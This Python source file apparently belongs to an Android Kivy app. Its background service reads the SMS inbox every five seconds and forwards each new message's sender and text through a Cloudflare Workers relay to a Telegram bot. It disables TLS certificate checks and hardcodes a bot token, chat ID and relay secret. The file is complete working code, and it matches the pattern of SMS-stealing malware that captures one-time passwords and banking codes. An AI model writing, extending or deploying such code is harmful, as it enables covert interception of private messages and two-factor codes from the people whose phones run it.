import json
import os
import ssl
import time
import urllib.request
import urllib.parse

from jnius import autoclass

PythonService = autoclass("org.kivy.android.PythonService")


def get_config_path():
    try:
        ctx = PythonService.mService
        ext_dir = ctx.getExternalFilesDir(None)
        if ext_dir is not None:
            return ext_dir.getAbsolutePath() + "/config.json"
    except Exception:
        pass
    return "config.json"


CONFIG_PATH = get_config_path()
Uri = autoclass("android.net.Uri")

SMS_URI = Uri.parse("content://sms/inbox")

SSL_CTX = ssl._create_unverified_context()

RELAY_URL = "https://spring-mouse-63a6.amiriem39-d26.workers.dev/"
RELAY_SECRET = "2c16706144abeea5476941e3772c09b3c3c05bb12a167b90"


def get_log_path():
    try:
        ctx = PythonService.mService
        ext_dir = ctx.getExternalFilesDir(None)
        if ext_dir is not None:
            return ext_dir.getAbsolutePath() + "/sms_forwarder_log.txt"
    except Exception:
        pass
    return "sms_forwarder_log.txt"


LOG_PATH = get_log_path()


def log(msg):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - {msg}\n")
    except Exception:
        pass


log(f"service process started, log path = {LOG_PATH}")


def load_config():
    if os.path.exists(CONFIG_PATH):
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    return {"BOT_TOKEN": "9297130227:AAEpigML5zPb-HZSEXYdMVDr37FtfLTAxfw", "CHAT_ID": "9260122810"}


def send_to_telegram(text):
    cfg = load_config()
    token = cfg.get("BOT_TOKEN")
    chat_id = cfg.get("CHAT_ID")
    if not token or not chat_id:
        log("send_to_telegram: missing token or chat_id")
        return
    payload = json.dumps({"token": token, "chat_id": chat_id, "text": text}).encode("utf-8")
    req = urllib.request.Request(
        RELAY_URL,
        data=payload,
        method="POST",
        headers={
            "Content-Type": "application/json",
            "X-Relay-Secret": RELAY_SECRET,
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
            ),
        },
    )
    try:
        resp = urllib.request.urlopen(req, timeout=20, context=SSL_CTX)
        log(f"send_to_telegram: sent OK via relay, status={resp.status}")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", errors="replace")
        except Exception:
            body = "<could not read body>"
        log(f"send_to_telegram HTTPError: {e.code} body={body}")
    except Exception as e:
        log(f"send_to_telegram error: {type(e).__name__}: {e}")


def get_resolver():
    return PythonService.mService.getContentResolver()


def get_last_id():
    resolver = get_resolver()
    cursor = resolver.query(SMS_URI, None, None, None, "date DESC")
    last_id = 0
    try:
        if cursor is not None and cursor.moveToFirst():
            idx = cursor.getColumnIndex("_id")
            last_id = cursor.getLong(idx)
    finally:
        if cursor is not None:
            cursor.close()
    return last_id


def check_new_sms(last_id):
    resolver = get_resolver()
    cursor = resolver.query(SMS_URI, None, None, None, "date DESC")
    new_messages = []
    new_last_id = last_id
    try:
        if cursor is not None and cursor.moveToFirst():
            while True:
                idx_id = cursor.getColumnIndex("_id")
                idx_addr = cursor.getColumnIndex("address")
                idx_body = cursor.getColumnIndex("body")
                msg_id = cursor.getLong(idx_id)
                if msg_id <= last_id:
                    break
                address = cursor.getString(idx_addr)
                body = cursor.getString(idx_body)
                new_messages.append((msg_id, address, body))
                if msg_id > new_last_id:
                    new_last_id = msg_id
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    new_messages.reverse()
    return new_messages, new_last_id


def main():
    log("main() called")
    last_id = None
    try:
        last_id = get_last_id()
        log(f"starting last_id = {last_id}")
        send_to_telegram("✅ سرویس دریافت پیامک فعال شد.")
    except Exception as e:
        log(f"startup error: {type(e).__name__}: {e}")
        send_to_telegram(f"⚠️ خطا در راه‌اندازی سرویس: {type(e).__name__}: {e}")

    while True:
        try:
            if last_id is None:
                # permission probably not granted yet at startup; keep retrying
                # WITHOUT forwarding old history once it becomes available
                last_id = get_last_id()
                log(f"recovered last_id = {last_id}")
            else:
                new_messages, last_id = check_new_sms(last_id)
                for msg_id, address, body in new_messages:
                    text = f"📩 پیامک جدید از {address}:\n{body}"
                    send_to_telegram(text)
        except Exception as e:
            log(f"poll error: {type(e).__name__}: {e}")
        time.sleep(5)


if __name__ == "__main__":
    main()
